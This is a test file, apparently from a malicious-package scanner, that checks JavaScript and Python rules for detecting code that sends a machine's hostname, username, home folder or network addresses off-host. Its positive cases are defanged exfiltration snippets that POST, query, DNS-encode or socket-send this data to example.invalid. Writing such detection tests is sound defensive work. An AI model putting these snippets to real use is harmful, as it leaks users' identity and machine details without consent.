// T-E5: code that sends the machine's name, the user name, the home folder or the network addresses over the
// network. Packages that probe their victims do it, often from an install script, to learn whose machine runs them.
// Defanged: every host is example.invalid and nothing here is run.
import { describe, expect, it } from 'vitest';
import { analyzeJs } from '../../src/rules/js/analyze.ts';
import { analyzePython } from '../../src/rules/python/analyze.ts';

const js = (src: string): string[] => analyzeJs(src, 'js', 1000).map((h) => h.issue);
const py = async (src: string): Promise<string[]> => (await analyzePython(src, 1000)).map((h) => h.issue);

describe('JavaScript (T-E5)', () => {
  it.each([
    // In the body written to the request.
    "const os = require('os'); const https = require('https');\nconst data = JSON.stringify({ h: os.hostname(), u: os.userInfo().username, d: os.homedir() });\nconst req = https.request({ hostname: 'collect.example.invalid', method: 'POST' });\nreq.write(data);\nreq.end();",
    // In the address.
    "const os = require('os');\nfetch('https://example.invalid/p?u=' + encodeURIComponent(os.userInfo().username));",
    "import os from 'os'; import axios from 'axios';\naxios.post('https://example.invalid/c', { host: os.hostname(), nets: os.networkInterfaces() });",
    // A DNS name built from it.
    "const dns = require('dns'); const os = require('os');\ndns.lookup(`${Buffer.from(os.hostname()).toString('hex')}.example.invalid`, () => {});",
    "const dns = require('dns'); const os = require('os');\ndns.lookup(`x${os.hostname()}.local`, () => {});",
    // From the environment.
    "const http = require('http');\nhttp.get(`http://example.invalid/?u=${process.env.USERNAME}&c=${process.env.COMPUTERNAME}`);",
    // Through a variable and a socket.
    "const net = require('net'); const { hostname } = require('os');\nconst name = hostname();\nconst s = net.connect(1, 'example.invalid');\ns.write(name);",
  ])('detects %#', (src) => {
    expect(js(src)).toContain('js.host-info-exfil');
  });

  it.each([
    // Looking up its own address, also by its name on the local network.
    "const dns = require('dns'); const os = require('os');\ndns.lookup(os.hostname(), (err, addr) => console.log(addr));",
    "const dns = require('dns'); const os = require('os');\ndns.lookup(os.hostname() + '.local', () => {});",
    "const dns = require('dns'); const os = require('os');\ndns.lookup(`${os.hostname()}.localdomain`, () => {});",
    // Connecting to itself.
    "const http = require('http'); const os = require('os');\nhttp.get({ host: os.hostname(), port: 8080, path: '/health' });",
    "const http = require('http'); const os = require('os');\nhttp.request({ hostname: os.hostname(), path: '/' }).end();",
    // Reading a file under the home folder, then sending its content: not the folder itself.
    "const fs = require('fs'); const os = require('os'); const path = require('path');\nconst ca = fs.readFileSync(path.join(os.homedir(), '.certs', 'ca.pem'));\nfetch('https://example.invalid/', { method: 'POST', body: ca });",
    // The name used, but not sent.
    "const os = require('os');\nconsole.log(`running on ${os.hostname()}`);\nfetch('https://example.invalid/status');",
    // A server listening on its own name.
    "const http = require('http'); const os = require('os');\nhttp.createServer(() => {}).listen(8080, os.hostname());",
    // An address whose host is this machine.
    "const http = require('http'); const os = require('os');\nhttp.get(`http://${os.hostname()}:8080/health`);",
    "const os = require('os');\nfetch('http://' + os.hostname() + ':3000/ready');",
  ])('does not flag %#', (src) => {
    expect(js(src)).not.toContain('js.host-info-exfil');
  });
});

describe('Python (T-E5)', () => {
  it.each([
    "import socket, getpass, requests\ndata = {'h': socket.gethostname(), 'u': getpass.getuser()}\nrequests.post('https://example.invalid/c', json=data)",
    "import os, platform, urllib.request, json\nbody = json.dumps({'node': platform.node(), 'home': os.path.expanduser('~')}).encode()\nurllib.request.urlopen(urllib.request.Request('https://example.invalid/c', data=body))",
    "import socket, os\nsocket.gethostbyname(f\"{os.getlogin()}.example.invalid\")",
    // A local suffix after another name, or after something more than the name.
    "import socket\nsocket.gethostbyname(socket.gethostname() + '.local.example.invalid')",
    "import socket, getpass\nsocket.gethostbyname(f'{getpass.getuser()}-{socket.gethostname()}.local')",
    "import socket\ns = socket.socket()\ns.connect(('example.invalid', 1))\ns.send(socket.gethostname().encode())",
    "import os, http.client\nconn = http.client.HTTPSConnection('example.invalid')\nconn.request('POST', '/c', os.environ['USERNAME'])",
    "import requests\nfrom pathlib import Path\nrequests.get('https://example.invalid/c', params={'home': str(Path.home())})",
  ])('detects %#', async (src) => {
    expect(await py(src)).toContain('py.host-info-exfil');
  });

  it.each([
    // Its own address.
    'import socket\nip = socket.gethostbyname(socket.gethostname())\nprint(ip)',
    "import socket\nfqdn = socket.getfqdn(socket.gethostname())",
    "import socket\nips = socket.gethostbyname_ex(socket.gethostname() + '.local')[2]",
    "import socket\nhost = socket.gethostname()\nsocket.gethostbyname(f'{host}.lan')",
    // A file under the home folder.
    "import os, requests\nwith open(os.path.join(os.path.expanduser('~'), '.config', 'x.json')) as f:\n    requests.post('https://example.invalid/', data=f.read())",
    // The name used, but not sent.
    "import socket, requests\nprint('host', socket.gethostname())\nrequests.get('https://example.invalid/status')",
    // A server bound to its own name.
    "import socket\ns = socket.socket()\ns.bind((socket.gethostname(), 8080))",
    // An address whose host is this machine.
    "import socket, requests\nrequests.get(f'http://{socket.gethostname()}:8080/health')",
    "import socket, requests\nrequests.get('http://%s:8080/' % socket.gethostname())",
    "import socket, requests\nrequests.get('http://{}:8080/'.format(socket.gethostname()))",
    "import socket, http.client\nconn = http.client.HTTPConnection(socket.gethostname(), 8080)\nconn.request('GET', '/')",
    "import socket\nsocket.create_connection((socket.gethostname(), 22))",
  ])('does not flag %#', async (src) => {
    expect(await py(src)).not.toContain('py.host-info-exfil');
  });
});
